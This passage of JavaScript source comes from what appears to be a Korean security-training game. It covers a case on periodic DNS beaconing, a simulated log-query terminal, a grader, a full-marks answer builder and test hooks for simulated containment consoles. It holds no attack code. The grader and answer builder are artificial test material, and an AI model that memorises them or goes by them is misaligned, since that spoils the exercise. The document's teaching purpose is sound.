    title: '비정상 DNS 질의', emoji: '📡',
    brief: isRed => `09:42, 단말 <code>${S2_DNS_HOST}</code>에서 외부 도메인으로 <b>규칙적 반복 DNS 질의</b>(비컨 패턴) 경보. ${isRed ? '승인된 평가자로서 <b>입증 가능한 것과 모르는 것</b>을 발견 보고서로 남기세요.' : '관제로서 <b>벤더 도메인을 차단하는 비용(가용성)</b>을 고려해 대응하세요.'} 주기성만으론 결론이 안 나요 — 평판·허용목록·엔트로피·payload를 교차검증하세요.`,
    outHint: `증거 조회 터미널 — <b>help</b>, <code>grep '09:41' dns.log</code>, 또는 위 증거 버튼을 눌러 보세요.`,
    placeholder: "soc$ grep '09:41' dns.log",
    questions: [{ id: 'q_what', t: '이 반복 질의는 C2 비컨인가, 정상 텔레메트리인가?' }, { id: 'q_exfil', t: 'DNS 터널링으로 데이터가 반출됐나?' }, { id: 'q_benign', t: '정상(벤더 텔레메트리/업데이트) 가능성은?' }],
    concs: [{ id: 'attr_c2', t: '주기적 질의는 공격자 C2 비컨/DNS 터널링이다' }, { id: 'attr_benign', t: '승인된 벤더 텔레메트리/업데이트의 정상 동작이다' }, { id: 'attr_unprovable', t: '기록만으로는 C2/정상 귀속 불가' }],
    scope: [{ id: 'sc_beacon_observed', t: '규칙적 외부 DNS 질의(비컨 패턴)는 관측됨(E1/E3)' }, { id: 'sc_exfil_unconfirmed', t: 'DNS 터널링 데이터 "반출"은 미확인(payload 미입증)' }, { id: 'sc_exfil_proven', t: 'DNS 터널링 데이터 반출이 입증됨', danger: true }],
    reval: [{ id: 'rv_pcap', t: '질의 payload(pcap) 재검증 필요' }, { id: 'rv_resolver', t: '리졸버/프록시 목적지 로그 재검증 필요' }],
    counterRed: '주기성만으로 C2로 단정하지 말 것 — 다수 EDR·업데이트 에이전트도 규칙적 비컨을 보낸다(E2 허용목록·평판 확인)',
    counterBlue: '경보=침해가 아닐 수 있다 — 벤더 텔레메트리 도메인을 차단하면 정상 보안 에이전트·업데이트가 끊긴다(가용성). 허용목록(E2)을 먼저 배제하라',
    overclaimMsg: '⚠️ 과잉단정: "DNS 터널링 반출 입증됨"은 payload(pcap) 증거가 없어 과한 결론이에요. 입증 가능한 최대치는 "규칙적 외부 질의(비컨 패턴) 관측"입니다.',
    truth: w => (w.truth === 'c2' ? 'DNS 터널링/비컨(공격자 C2)' : w.truth === 'benign' ? '승인된 벤더 텔레메트리/업데이트의 정상 동작' : '귀속 불가(지표는 있으나 핵심 기록 부족)'),
    truthExtra: w => `데이터 반출 ${w.missingLog === 'pcap' ? '확인 불가(payload/pcap 누락)' : '미입증(질의 메타데이터만 관측)'}`,
    lesson: '주기적 DNS 질의는 C2 비컨일 수도, 보안 에이전트·업데이트의 정상 텔레메트리일 수도 있어요. 도메인 평판·허용목록·엔트로피/주기·payload를 교차검증해 "입증 가능한 것(비컨 관측)"과 "모르는 것(실제 반출)"을 나누고, 벤더 도메인을 차단하는 가용성 비용을 저울질하세요.',
  },
};
// 증거 질의 — cat/grep/ls/help + SELECT(미니 SQL 엔진 재사용). {lines, reveal:[Eid]}  (사건의 c.files/c.db 사용)
function s2FileById(c, name) { const n = String(name).toLowerCase(); return (c.files || []).find(f => f.file.toLowerCase() === n || f.id.toLowerCase() === n || (f.alias || []).some(a => n.indexOf(a) >= 0)) || null; }
function s2RenderFile(f) { return [f.header].concat(f.rows); }
function s2Query(c, cmd) {
  const t = String(cmd || '').trim(); if (!t) return { lines: [], reveal: [] };
  const low = t.toLowerCase();
  const names = (c.files || []).map(f => f.file).join(' · ');
  if (low === 'help' || low === '?') return { lines: ['증거 조회 명령:', '  ls                     — 증거 파일 목록', '  cat <파일>             — 전체 보기 (' + names + ')', "  grep '<패턴>' <파일>    — 패턴이 들어간 줄만", '  SELECT ... FROM <table> WHERE ...   — 미니 SQL 질의', '  (오른쪽에서 결론을 작성해 제출하세요)'], reveal: [] };
  if (low === 'ls') return { lines: (c.files || []).map(f => `${f.file}  (${f.id})  ${f.chip.replace(/^E\d |^DLP |^EG /, '')}`), reveal: [] };
  let m = t.match(/^cat\s+(.+)$/i);
  if (m) { const f = s2FileById(c, m[1].trim()); if (!f) return { lines: [`cat: ${m[1].trim()}: 그런 파일이 없어요 (ls로 목록 확인)`], reveal: [] }; return { lines: s2RenderFile(f), reveal: [f.id] }; }
  m = t.match(/^grep\s+(?:-i\s+)?['"]?(.*?)['"]?\s+(\S+)$/i);
  if (m) { const pat = m[1], f = s2FileById(c, m[2]); if (!f) return { lines: [`grep: ${m[2]}: 그런 파일이 없어요`], reveal: [] }; const body = f.rows.filter(l => l.indexOf(pat) >= 0); return { lines: body.length ? body : ['조회 성공 · 일치 0건 (' + f.id + '에서 "' + pat + '" 없음)'], reveal: body.length ? [f.id] : [] }; }
  if (/^select\b/i.test(t)) {
    try { const r = sqlRun(c.db, t.replace(/;+\s*$/, '')); const res = r.results[0]; if (!res || res.error) return { lines: ['SQL 오류 — 문법을 확인하세요 (예: SELECT * FROM ' + Object.keys(c.db.tables)[0] + ")"], reveal: [] }; const cols = res.columns; const head = cols.join(' | '); const rows = res.rows.map(rw => cols.map(k2 => rw[k2]).join(' | ')); let id = null; for (const tb in (c.sqlReveal || {})) if (new RegExp('\\b' + tb + '\\b', 'i').test(t)) id = c.sqlReveal[tb]; return { lines: rows.length ? [head, '─'.repeat(Math.min(60, head.length + 8))].concat(rows) : ['조회 성공 · 일치 0건'], reveal: rows.length && id ? [id] : [] }; }
    catch (e) { return { lines: ['SQL 오류 — 문법을 확인하세요'], reveal: [] }; }
  }
  return { lines: [`${t.split(/\s+/)[0]}: 알 수 없는 명령 (help 참고)`], reveal: [] };
}
// ── 결정적 채점: 구조화 선택만 (사건의 key.scopeCorrect/scopeOverclaim 사용) ──
function s2Score(c, sub) {
  const k = c.key, cfg = c.cfg, ev = new Set(sub.evidence || []), scope = new Set(sub.scope || []), reval = new Set(sub.reval || []);
  const need = k.reqEvidence, got = need.filter(x => ev.has(x)).length;
  const link = got >= need.length ? 2 : got >= 1 ? 1 : 0;
  const concOk = sub.conclusion === k.attr || (k.altAttr || []).indexOf(sub.conclusion) >= 0;
  const overclaim = scope.has(k.scopeOverclaim);
  const scopeOk = (k.scopeCorrect || []).every(x => scope.has(x)) && !overclaim;
  let obs = overclaim ? 0 : (concOk && scopeOk) ? 2 : (concOk || scopeOk) ? 1 : 0;
  if (c.diff !== 'easy' && !sub.revised) obs = Math.min(obs, 1);
  let role;
  if (c.role === 'red') { const needR = k.reval; const gotR = needR.filter(x => reval.has(x)).length; const wrong = [...reval].some(x => x !== 'rv_none' && needR.indexOf(x) < 0); role = needR.length === 0 ? 2 : gotR >= needR.length ? (wrong ? 1 : 2) : gotR >= 1 ? 1 : 0; }
  else { role = sub.containment === k.containment ? (sub.containment === 'ct_isolate' ? (sub.conditions ? 2 : 1) : 2) : (sub.containment ? 1 : 0); }
  const axes = { link: link, obs: obs, role: role };
  let total, max;
  if (c.diff === 'easy') { total = link; max = 2; }
  else if (c.diff === 'normal') { total = link + obs; max = 4; }
  else { total = link + obs + role; max = 6; }
  const ratio = max ? total / max : 0;
  const grade = (total === max && (c.diff === 'easy' || sub.revised)) ? 'S' : ratio >= 0.8 ? 'A' : ratio >= 0.5 ? 'B' : 'C';
  const fb = [];
  if (link < 2) fb.push('🔗 근거 연결: 결론을 뒷받침할 증거(' + need.join('·') + ')를 모두 수집·첨부하세요.');
  if (overclaim) fb.push(cfg.overclaimMsg);
  else if (obs < 2 && c.diff !== 'easy') fb.push('🔭 관찰 vs 추정: 관측된 사실과 미확인 범위를 구분하고, 반증 가설을 확인한 뒤 결론을 확정하세요.');
  if (c.diff === 'hard' && role < 2) fb.push(c.role === 'red' ? '🧪 재검증: 누락된 기록(' + (k.reval.join('·') || '없음') + ')을 재검증 항목으로 지정하세요.' : '🛡️ 대응: 업무 영향·오탐을 고려해 ' + (k.containment === 'ct_watch' ? '관찰 유지' : '제한적 격리') + '를 택하고, 격리 시 승인 조건·철회 시점을 남기세요.');
  if (!fb.length) fb.push('🏆 정확한 판단 — 근거·관찰/추정 구분·역할 결정이 모두 증거와 일치해요.');
  return { axes: axes, total: total, max: max, grade: grade, feedback: fb, attribution: k.attr };
}
// 특정 사건·역할·난이도의 만점 제출(테스트·모범답 참조용)
function s2ModelSubmission(c) {
  const k = c.key; return { conclusion: k.attr, evidence: k.reqEvidence.slice(), scope: (k.scopeCorrect || []).slice(), reval: k.reval.slice(), containment: k.containment, conditions: k.containment === 'ct_isolate', revised: true };
}
/* ── 시즌2 UI 상태 + 흐름 ── */
let S2 = null;
function s2Diffs() { return [{ k: 'easy', t: '🎓 쉬움 · 입문' }, { k: 'normal', t: '🧑‍💻 보통 · 주니어' }, { k: 'hard', t: '🥷 어려움 · 시니어' }]; }
function s2LobbyTile() {
  return `<button class="cattile s2tile" data-act="season2"><span class="ci">🧪</span><span class="cb"><b>시즌2 · 증거 추론 사건 <span class="lv">베타</span></b><small>미끼 문서 경보·동시 세션 하이재킹·비정상 DNS 질의 — 창·방패가 각자 조사해 "입증 가능한 것"과 "모르는 것"을 가려내요. 같은 앱, 시즌1은 그대로.</small></span></button>`;
}
function openS2Pick() {
  const caseBtns = Object.values(S2_CASES).map((cs, i) => `<button class="s2case${i === 0 ? ' on' : ''}" data-s2case="${cs.id}">${cs.ic} ${cs.name}</button>`).join('') + `<button class="s2case" data-s2case="__rand">🎲 랜덤</button>`;
  const roleBtns = `<button class="btn main" data-s2role="red">🗡️ 창 — 승인된 평가자</button><button class="btn main" data-s2role="blue">🛡️ 방패 — 관제/대응</button>`;
  const diffBtns = s2Diffs().map(d => `<button class="s2diff${(G.diff || 'normal') === d.k ? ' on' : ''}" data-s2diff="${d.k}">${d.t}</button>`).join('');
  byId('s2Body').innerHTML = `<div class="s2pick"><p class="sub">사건 선택</p><div class="s2cases">${caseBtns}</div><p class="sub" style="margin-top:14px">어느 관점으로 조사할까요?</p><div class="s2roles">${roleBtns}</div><p class="sub" style="margin-top:14px">난이도</p><div class="s2diffs">${diffBtns}</div><p class="s2note">쉬움=근거 한 줄↔결론 · 보통=자료 2개+반대 가설 · 어려움=조건부 결론·"귀속 불가"가 정답일 수 있음. 모든 조사·기록은 이 브라우저에만 저장돼요.</p></div>`;
  byId('s2Title').textContent = '🧪 시즌2 — 증거 추론';
  let diff = G.diff || 'normal', caseId = Object.keys(S2_CASES)[0];
  byId('s2Body').querySelectorAll('[data-s2case]').forEach(b => b.addEventListener('click', () => { caseId = b.dataset.s2case; byId('s2Body').querySelectorAll('[data-s2case]').forEach(x => x.classList.toggle('on', x === b)); }));
  byId('s2Body').querySelectorAll('[data-s2diff]').forEach(b => b.addEventListener('click', () => { diff = b.dataset.s2diff; byId('s2Body').querySelectorAll('[data-s2diff]').forEach(x => x.classList.toggle('on', x === b)); }));
  byId('s2Body').querySelectorAll('[data-s2role]').forEach(b => b.addEventListener('click', () => { SFX.blip(); const keys = Object.keys(S2_CASES); const t = caseId === '__rand' ? keys[Math.floor(Math.random() * keys.length)] : caseId; startSeason2(b.dataset.s2role, diff, null, t); }));
  byId('s2Modal').hidden = false;
}
function startSeason2(role, diff, seed, type) {
  if (DIFFS[diff]) G.diff = diff; else diff = G.diff || 'normal';
  seed = seed || Math.random().toString(36).slice(2, 8).toUpperCase();
  const c = genS2Case(seed, role, diff, type);
  stopMission();
  M = { s2: true, def: { side: role, title: c.cfg.title, random: false }, diff: DIFFS[diff] || DIFFS.normal, t0: Date.now(), hintI: 0 };
  S2 = { c: c, role: role, step: 'investigate', collected: new Set(), question: null, conclusion: null, scope: new Set(), reval: new Set(), containment: null, conditions: false, revised: false, finalized: false, note: '' };
  byId('lobby').hidden = true; byId('result').hidden = true;
  try { funnelEnter(); } catch (e) {}
  byId('s2Modal').hidden = false;
  s2RenderFlow();
}
function s2EvidenceChips() {
  return (S2.c.files || []).map(f => { const on = S2.collected.has(f.id); return `<button class="s2chip${on ? ' on' : ''}" data-s2cat="${f.id}">${on ? '✓ ' : ''}${f.chip}</button>`; }).join('');
}
function s2catCmd(id) { const f = (S2.c.files || []).find(x => x.id === id); return 'cat ' + (f ? f.file : id); }
function s2RunQuery(cmd) {
  const out = byId('s2Out'); const res = s2Query(S2.c, cmd);
  out.innerHTML += `<div class="s2cmd">soc$ ${esc(cmd)}</div>` + res.lines.map(l => `<div class="s2line">${esc(l)}</div>`).join('');
  out.scrollTop = out.scrollHeight;
  if (res.reveal && res.reveal.length) {
    res.reveal.forEach(id => S2.collected.add(id)); try { funnelFirst('evidence'); } catch (e) {}
    byId('s2Chips').innerHTML = s2EvidenceChips(); s2WireChips();
    byId('s2Body').querySelectorAll('[data-s2ev]').forEach(cb => { if (S2.collected.has(cb.dataset.s2ev)) cb.disabled = false; });
  }
}
function s2WireChips() { byId('s2Chips').querySelectorAll('[data-s2cat]').forEach(b => b.addEventListener('click', () => s2RunQuery(s2catCmd(b.dataset.s2cat)))); }
function s2RenderFlow() {
  const c = S2.c, cfg = c.cfg, isRed = S2.role === 'red', diff = c.diff;
  const qHtml = cfg.questions.map(q => `<label class="s2q"><input type="radio" name="s2q" value="${q.id}"${S2.question === q.id ? ' checked' : ''}> ${q.t}</label>`).join('');
  const concHtml = cfg.concs.map(o => `<option value="${o.id}"${S2.conclusion === o.id ? ' selected' : ''}>${o.t}</option>`).join('');
  const scopeHtml = cfg.scope.map(o => `<label class="s2ck${o.danger ? ' danger' : ''}"><input type="checkbox" data-s2scope="${o.id}"${S2.scope.has(o.id) ? ' checked' : ''}> ${o.t}</label>`).join('');
  const revalHtml = cfg.reval.map(o => `<label class="s2ck"><input type="checkbox" data-s2reval="${o.id}"${S2.reval.has(o.id) ? ' checked' : ''}> ${o.t}</label>`).join('');
  const roleHtml = isRed
    ? `<div class="s2sec"><h4>🧪 재검증 필요 기록 (창)</h4>${revalHtml}</div>`
    : `<div class="s2sec"><h4>🛡️ 대응 결정 (방패)</h4><label class="s2ck"><input type="radio" name="s2ct" data-s2ct="ct_watch"${S2.containment === 'ct_watch' ? ' checked' : ''}> 관찰 유지 (정상일 수 있어 중단 비용 큼)</label><label class="s2ck"><input type="radio" name="s2ct" data-s2ct="ct_isolate"${S2.containment === 'ct_isolate' ? ' checked' : ''}> 제한적 격리</label><label class="s2ck s2cond"><input type="checkbox" data-s2cond${S2.conditions ? ' checked' : ''}> 격리 시 승인 조건·철회 시점·잔여 위험을 인계</label></div>`;
  const counter = diff !== 'easy' ? `<div class="s2sec"><button class="btn s2revise${S2.revised ? ' done' : ''}" id="s2Revise">${S2.revised ? '✓ 반증 가설 확인함' : '🔄 반증 가설 확인 후 결론 수정 (1회)'}</button>${S2.revised ? `<p class="s2note">반증: "${isRed ? cfg.counterRed : cfg.counterBlue}". 이제 결론을 확정하세요.</p>` : '<p class="s2note">보통·어려움은 반증 가설을 확인해야 결론이 만점 처리돼요.</p>'}</div>` : '';
  byId('s2Title').textContent = (isRed ? '🗡️ 창' : '🛡️ 방패') + ' · ' + cfg.title + ' (' + ({ easy: '쉬움', normal: '보통', hard: '어려움' }[diff]) + ')';
  byId('s2Body').innerHTML = `
    <div class="s2grid">
      <div class="s2left">
        <div class="s2brief">${cfg.brief(isRed)}</div>
        <div class="s2chips" id="s2Chips">${s2EvidenceChips()}</div>
        <div class="s2out" id="s2Out"><div class="s2line">${cfg.outHint}</div></div>
        <form class="s2form" id="s2QForm"><input id="s2In" autocomplete="off" spellcheck="false" placeholder="${cfg.placeholder}"><button class="btn" type="submit">조회</button></form>
      </div>
      <div class="s2right">
        <div class="s2sec"><h4>① 질문 고르기</h4>${qHtml}</div>
        <div class="s2sec"><h4>② 결론 (귀속)</h4><select id="s2Conc"><option value="">— 선택 —</option>${concHtml}</select></div>
        <div class="s2sec"><h4>③ 증거 연결 <small>(수집한 것만 체크 가능)</small></h4><div id="s2EvSel">${(c.files || []).map(f => `<label class="s2ck"><input type="checkbox" data-s2ev="${f.id}"${S2.collected.has(f.id) ? '' : ' disabled'}${(S2.evidence || []).indexOf(f.id) >= 0 ? ' checked' : ''}> ${f.id} 를 근거로 사용</label>`).join('')}</div></div>
        <div class="s2sec"><h4>④ 입증 범위</h4>${scopeHtml}</div>
        ${roleHtml}
        ${counter}
        <div class="s2sec"><h4>메모 (선택 · 저장만, 미채점)</h4><textarea id="s2Note" rows="2" placeholder="발견 보고서 요지 — 사람이 읽도록 보관됩니다">${esc(S2.note || '')}</textarea></div>
        <div class="s2result" id="s2ScoreBox" hidden></div>
        <div class="row"><button class="btn" id="s2Quit" type="button">나가기</button><button class="btn main" id="s2Submit" type="button">제출</button></div>
      </div>
    </div>`;
  s2WireChips();
  byId('s2QForm').addEventListener('submit', e => { e.preventDefault(); const v = byId('s2In').value.trim(); byId('s2In').value = ''; if (v) s2RunQuery(v); });
  byId('s2Body').querySelectorAll('input[name=s2q]').forEach(r => r.addEventListener('change', () => { S2.question = r.value; }));
  byId('s2Conc').addEventListener('change', e => { S2.conclusion = e.target.value || null; });
  byId('s2Note').addEventListener('input', e => { S2.note = e.target.value.slice(0, 600); });
  const rev = byId('s2Revise'); if (rev) rev.addEventListener('click', () => { S2.revised = true; SFX.blip(); s2SyncFromForm(); s2RenderFlow(); });
  byId('s2Quit').addEventListener('click', () => { byId('s2Modal').hidden = true; S2 = null; openLobby(); });
  byId('s2Submit').addEventListener('click', s2Submit);
}
function s2SyncFromForm() {
  if (!byId('s2Conc')) return;
  S2.conclusion = byId('s2Conc').value || null;
  S2.scope = new Set([...byId('s2Body').querySelectorAll('[data-s2scope]:checked')].map(x => x.dataset.s2scope));
  S2.reval = new Set([...byId('s2Body').querySelectorAll('[data-s2reval]:checked')].map(x => x.dataset.s2reval));
  S2.evidence = [...byId('s2Body').querySelectorAll('[data-s2ev]:checked')].map(x => x.dataset.s2ev);
  const ct = byId('s2Body').querySelector('[data-s2ct]:checked'); S2.containment = ct ? ct.dataset.s2ct : null;
  const cond = byId('s2Body').querySelector('[data-s2cond]'); S2.conditions = !!(cond && cond.checked);
  const note = byId('s2Note'); if (note) S2.note = note.value.slice(0, 600);
}
function s2Submit() {
  s2SyncFromForm();
  if (!S2.conclusion) { toast('②에서 결론을 하나 고르세요', true); return; }
  if (!S2.evidence || !S2.evidence.length) { toast('③에서 결론을 뒷받침할 증거를 하나 이상 연결하세요(먼저 조회해 수집)', true); return; }
  const sub = { conclusion: S2.conclusion, evidence: S2.evidence, scope: [...S2.scope], reval: [...S2.reval], containment: S2.containment, conditions: S2.conditions, revised: S2.revised };
  const sc = s2Score(S2.c, sub);
  if (!S2.firstScore) S2.firstScore = sc;
  if (!S2.finalized && !S2.toppedUp) {
    S2.toppedUp = true;
    const box = byId('s2ScoreBox'); box.hidden = false;
    box.innerHTML = `<b>잠정 평가 ${sc.grade} · ${sc.total}/${sc.max}</b>` + sc.feedback.map(f => `<div class="s2fb">${esc(f)}</div>`).join('') + `<div class="s2topup">빠진 근거를 한 번 보완한 뒤 <b>최종 제출</b>할 수 있어요. 첫 판단과 최종 판단 모두 기록돼요.</div>`;
    byId('s2Submit').textContent = '최종 제출 ✓';
    box.scrollIntoView({ block: 'nearest' });
    return;
  }
  S2.finalized = true;
  finishSeason2(sc);
}
function finishSeason2(sc) {
  try {
    const store = JSON.parse(localStorage.getItem('ss_s2_submissions') || '[]');
    store.push({ at: Date.now(), case: S2.c.type, seed: S2.c.seed, role: S2.role, diff: S2.c.diff, grade: sc.grade, total: sc.total, max: sc.max, attribution: sc.attribution, first: S2.firstScore ? { grade: S2.firstScore.grade, total: S2.firstScore.total } : null, note: S2.note || '' });
    while (store.length > 200) store.shift();
    localStorage.setItem('ss_s2_submissions', JSON.stringify(store));
  } catch (e) {}
  byId('s2Modal').hidden = true;
  const cfg = S2.c.cfg, w = S2.c.w;
  const lost = sc.grade === 'C';
  const seal = { S: '🏅', A: '✅', B: '🟡', C: '🟠' }[sc.grade] || '✅';
  const sub = `실제 정답: ${cfg.truth(w)} · ${cfg.truthExtra(w)}. ${sc.feedback[0] || ''}`;
  const stats = `🏅 ${sc.grade} · 점수 ${sc.total}/${sc.max} · 역할 ${S2.role === 'red' ? '창(평가자)' : '방패(관제)'} · 난이도 ${({ easy: '쉬움', normal: '보통', hard: '어려움' }[S2.c.diff])}${S2.firstScore && S2.firstScore.total !== sc.total ? ` · 첫 판단 ${S2.firstScore.total}→최종 ${sc.total}` : ''}`;
  finishMission(seal, sc.grade === 'C' ? '재조사 권장' : '조사 완료 · ' + sc.grade, sub, [], cfg.lesson, lost, stats, '배운 것');
  S2 = null;
}

function boot() {
  // 3D(WebGL) 초기화 실패가 게임 전체를 막지 않게 분리한다. 사건조사실은 본질적으로 터미널·로그 기반이라
  // 3D 배경이 없어도 완주 가능하다. 실패 시 배경만 끄고 로비·작전·온보딩은 그대로 진행한다.
  let scene3dOk = true;
  try { initScene(); } catch (e) { scene3dOk = false; renderer = null; try { byId('stage').style.display = 'none'; } catch (_) {} }
  renderHud(); openLobby(); byId('loader').hidden = true;
  if (scene3dOk) { try { animate(); } catch (e) { scene3dOk = false; renderer = null; } }
  if (!scene3dOk) toast('3D 배경을 띄우지 못했어요(WebGL 미지원/비활성). 게임은 그대로 — 터미널·로그 기반으로 진행돼요', true);
  if (saveRecovered) { persist(); toast('저장 데이터 일부가 손상돼 기본값으로 복구했어요', true); }
  const cq = new URLSearchParams(location.search).get('c'); if (cq) { const ch = unpackChallenge(cq); if (ch) startChallenge(ch); else toast('도전장 코드가 올바르지 않아요', true); }
  else if (!G.onboarded) openOnboard();
  window.__inc = { ir: {
      start: (seed, diff, type, profile) => { if (diff && DIFFS[diff]) G.diff = diff; const s = seed || 'IRTEST'; const m = genBlueIRCase(s, { type: type || 'sqli', profile: profile }); ALL_MISSIONS[m.id] = m; startMission(m.id); beginMission(); },
      tagAttacks: () => { [...document.querySelectorAll('#slog .sline[data-truth="a"]:not([data-t])')].forEach(el => el.click()); return M && M.ir && M.ir.triage; },
      triageState: () => M && M.ir && { triage: Object.assign({}, M.ir.triage), needs: M.ir.triageNeeds.slice(), triaged: irTriaged(), dwell: irDwellSec(), corr: M.ir.corr ? { need: [...M.ir.corr.need], got: [...M.ir.corr.got] } : null },
      lines: () => [...document.querySelectorAll('#slog .sline')].map(el => ({ src: el.dataset.src, truth: el.dataset.truth, flagged: el.classList.contains('atk'), classified: el.dataset.t || null, text: el.textContent })),
      clickLine: (needle) => { const el = [...document.querySelectorAll('#slog .sline:not([data-t])')].find(x => x.textContent.indexOf(needle) >= 0); if (!el) return null; const truth = el.dataset.truth; el.click(); return { truth, text: el.textContent }; },
      emitCorr: (src) => { if (!M || !M.ir || !M.ir.corr) return false; const cl = irCorrLines(M.ir)[src]; if (cl) irEmit(cl); return true; },
      completeTriage: () => {
        if (!M || !M.ir) return false;
        for (let r = 0; r < 16 && !irTriaged(); r++) {
          M.ir.lastAtkTick = M.ir.tick; irEmit(irDef().nextLine(M.ir));
          if (M.ir.corr) [...M.ir.corr.need].forEach(src => { const cl = irCorrLines(M.ir)[src]; if (cl) irEmit(cl); });
          [...document.querySelectorAll('#slog .sline[data-truth="a"]:not([data-t])')].forEach(el => el.click());
          M.ir.tick += 5;
        }
        return irTriaged();
      },
      waf: cfg => { cfg = cfg || {}; irOpenConsole('waf'); byId('wafField').value = cfg.field || 'query'; byId('wafParam').value = cfg.param !== undefined ? cfg.param : 'id'; byId('wafMatch').value = cfg.match || 'sqli'; if (byId('wafPL')) byId('wafPL').value = cfg.pl !== undefined ? String(cfg.pl) : '2'; byId('wafAction').value = cfg.action || 'block'; byId('wafApply').click(); return M.ir.contain.waf; },
      vault: (path) => { irOpenConsole('vault'); const sel = path || M.ir.inc.secret.path; const row = [...document.querySelectorAll('#sact .ir-secret')].find(r => r.dataset.path === sel); if (row) { row.querySelector('.ir-revoke').click(); row.querySelector('.ir-rotate').click(); } return M.ir.contain.vault; },
      fixCode: src => { irOpenConsole('code'); if (src !== undefined) byId('codeEdit').value = src; byId('codeApply').click(); return M.ir.contain.code; },
      session: (user) => { irOpenConsole('session'); const sel = user || M.ir.inc.victim; const row = [...document.querySelectorAll('#sact .ir-secret')].find(r => r.dataset.u === sel); if (row) row.querySelector('.ir-rotate').click(); return M.ir.contain.session; },
      fw: (cfg) => { cfg = cfg || {}; irOpenConsole('fw'); byId('fwChain').value = cfg.chain || 'INPUT'; byId('fwIp').value = cfg.ip !== undefined ? cfg.ip : M.ir.inc.atkIp; byId('fwAction').value = cfg.action || 'DROP'; byId('fwApply').click(); return M.ir.contain.fw; },
      cookie: (text) => { irOpenConsole('cookie'); if (text !== undefined) byId('ckEdit').value = text; byId('ckApply').click(); return M.ir.contain.cookie; },
      token: (user) => { irOpenConsole('token'); const sel = user || M.ir.inc.attacker; const row = [...document.querySelectorAll('#sact .ir-secret')].find(r => r.dataset.u === sel); if (row) row.querySelector('.ir-revoke').click(); return M.ir.contain.token; },
      gateway: (cfg) => { cfg = cfg || {}; irOpenConsole('gateway'); byId('gwPath').value = cfg.path !== undefined ? cfg.path : M.ir.inc.adminPath.replace(/\/users$/, '/*'); byId('gwRole').value = cfg.role || 'admin'; byId('gwAction').value = cfg.action || 'enforce'; byId('gwApply').click(); return M.ir.contain.gateway; },
      opa: (text) => { irOpenConsole('opa'); if (text !== undefined) byId('opaEdit').value = text; byId('opaApply').click(); return M.ir.contain.opa; },
      cloudflare: (cfg) => { cfg = cfg || {}; irOpenConsole('cf'); byId('cfPath').value = cfg.path !== undefined ? cfg.path : M.ir.inc.loginPath; byId('cfRate').value = cfg.threshold !== undefined ? cfg.threshold : 10; byId('cfBot').value = cfg.bot || 'challenge'; byId('cfApply').click(); return M.ir.contain.cf; },
      tailscale: (cfg) => { cfg = cfg || {}; irOpenConsole('ts'); byId('tsIngress').value = cfg.ingress || 'remove'; byId('tsAcl').value = cfg.acl || 'admin'; byId('tsApply').click(); return M.ir.contain.ts; },
      mfa: (cfg) => { cfg = cfg || {}; irOpenConsole('mfa'); byId('mfaOtp').value = cfg.otp || 'required'; byId('mfaLock').value = cfg.lockout || 'on'; if (byId('mfaLockN')) byId('mfaLockN').value = cfg.failN !== undefined ? cfg.failN : ''; byId('mfaApply').click(); return M.ir.contain.mfa; },
      setExfil: v => { if (M && M.ir) M.ir.exfil = v; },
      forceAdapt: () => { if (M && M.ir && M.ir.ai) { M.ir.ai.nextAdaptTick = M.ir.tick; irAttackerThink(); return M.ir.ai.adaptCount; } return 0; },
      state: () => M && M.ir && { type: M.ir.type, profile: M.ir.profile && M.ir.profile.key, rate: M.ir.rate, exfil: M.ir.exfil, phase: M.ir.phase, contain: Object.assign({}, M.ir.contain), triage: Object.assign({}, M.ir.triage), triageNeeds: M.ir.triageNeeds.slice(), triaged: irTriaged(), dwell: irDwellSec(), corr: M.ir.corr ? { need: [...M.ir.corr.need], got: [...M.ir.corr.got] } : null, fp: M.ir.fp, availability: M.ir.availability, grade: irGrade().g, won: M.won, lost: M.lost, logs: document.querySelectorAll('#slog .sline').length, atkLines: document.querySelectorAll('#slog .sline.atk').length, trueAtkLines: document.querySelectorAll('#slog .sline[data-truth="a"]').length, ai: M.ir.ai && { adaptCount: M.ir.ai.adaptCount, surge: (M.ir.tick < M.ir.ai.surgeUntil ? M.ir.ai.surge : 1), surgeActive: M.ir.tick < M.ir.ai.surgeUntil, adaptEvery: M.ir.ai.adaptEvery, lastPivot: M.ir.ai.lastPivot }, rootDone: irRootDone(), edgeDone: irEdgeDone() },
    }, rand: (kind, seed, diff) => { if (diff && DIFFS[diff]) G.diff = diff; startRandom(kind, seed); beginMission(); }, randB: (kind, seed, diff) => { if (diff && DIFFS[diff]) G.diff = diff; startBlueRandom(kind, seed); beginMission(); }, gen: genCase, genB: genBlueCase, pack: packChallenge, unpack: unpackChallenge, challenge: (code, diff) => { if (diff && DIFFS[diff]) G.diff = diff; startChallenge(unpackChallenge(code)); beginMission(); }, start: (id, diff) => { if (diff && DIFFS[diff]) G.diff = diff; startMission(id); beginMission(); }, diff: d => { if (DIFFS[d]) { G.diff = d; persist(); } }, state: () => M && { side: M.def.side, user: M.user, pwd: M.pwd, won: M.won, lost: M.lost, stage: M.stageI, meter: M.meter, trace: M.trace, noise: M.noise, detected: M.detected, goal: M.goal, pivot: M.pivot, hostname: M.hostname, onArena: M.onArena, net: M.net, pvp: PVP.on }, run: s => M && M.def.side === 'red' && runCmd(s), act: i => { const st = M.def.stages[M.stageI]; chooseAct(st, i); }, pickTech: () => { const st = M.def.stages[M.stageI]; const b = [...document.querySelectorAll('#sact .acts.tech button')].find(x => x.dataset.tk === st.tech); if (b) { b.click(); return true; } return false; }, pickRoot: () => { const b = [...document.querySelectorAll('#cxOpts button')].find(x => x.dataset.tk === M.def.rootTech); if (b) { b.click(); return true; } return false; }, techOpts: () => techChoices, g: () => G, m: () => M };
}
if (window.THREE) boot(); else addEventListener('load', () => window.THREE ? boot() : (byId('loader').textContent = '3D 라이브러리를 불러오지 못했어요.'));
